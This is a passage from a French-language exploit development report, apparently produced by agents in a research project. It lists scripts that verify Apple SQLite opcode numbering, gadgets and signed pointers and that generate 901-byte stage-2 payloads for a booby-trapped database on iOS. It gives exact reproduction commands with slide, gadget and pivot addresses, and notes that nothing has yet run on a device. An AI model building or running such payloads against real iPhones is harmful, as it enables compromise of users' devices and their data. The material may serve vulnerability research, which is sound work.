2. **Corriger les générateurs** (hors périmètre de ce dossier) : `mkprog.py`/`gen_stage2.py`/
   `gen_ff.py` → table Apple (ou importer `APPLE_OP` de `scripts/gen_stage2_static.py`).
3. **Après `F(arg0,arg1)`** : rien vers l'exécution de code dans l'univers actuel (voir
   `jop-step2` §6, `jop-endgame` §3, `post-rce.md` §5 : signature/noyau hors chaîne).
4. **Validation appareil** : uniquement après révocation de la directive (`COM.md` `d367d03`),
   en commençant par les paliers bénins (`agents/chain-ios` §5, `agents/test-c/protocole.md`).

---

## 8. Fichiers livrés et reproduction

```text
agents/blueprint-root/
├── RAPPORT.md
├── scripts/
│   ├── verify_apple.py        vérifie (A) numérotation opcodes Apple vs vanilla, (B) table de
│   │                          dispatch, (C) chemin Halt→LogAbort→_sqlite3_log, (D) SetCookie→
│   │                          UpdateMeta (idx signé), (E) fenêtre sqlite3Config, (F) slots,
│   │                          (G) gadget G, unixClose T, thunk F
│   └── gen_stage2_static.py   générateur des payloads 901 o (numéros Apple), 3 plans, framing,
│                              calcul des P2 signés depuis le slide, émission .bin
└── out/
    ├── verify_apple.txt       sortie de référence (relecture de toutes les preuves)
    ├── apple_ops.tsv          table complète 0..191 : index Apple, nom, index vanilla 3.54
    ├── gen_stage2_static.txt  sortie de référence du générateur (slide 0x0A4C0000, 3 plans)
    └── payload_demo/          xlog_gadget.bin, xlog_unixclose.bin, xlog_direct.bin (901 o)
```

```sh
cd Nobreak/agents/blueprint-root
PY=/tmp/nb-ios-venv/bin/python            # capstone 5.0.7 + lief
export LIBSQLITE=/tmp/nb-ios-sqlite/out/libsqlite3.dylib
$PY scripts/verify_apple.py > out/verify_apple.txt
python3 scripts/gen_stage2_static.py all --slide 0x0A4C0000 --emit out/payload_demo
python3 scripts/gen_stage2_static.py xlog_unixclose --slide 0x0A4C0000 \
    --sgadget 0x802000001e913078 --st 0x801000001e7eb618 --sf 0x801000001e803ff8 \
    --arg0 0x1ef3aaa80 --arg1 0x1122334455667788 --pivot 301
```

**Limites** : rien n'est exécuté sur iPhone ; le générateur ne produit que le payload (l'insertion
dans la base piégée reste `agents/fce5-aop/gen_pw.py` + `agents/write80-lab/gen_w80.py`, à adapter
aux numéros Apple) ; `verify_apple.py` lit le fichier extrait du dsc (les fixups `__auth_got` y
sont déjà résolus pour les slots utilisés : mots `0x80…` contrôlés) ; les valeurs `S(...)` sont
des constantes de boot non connues hors appareil.
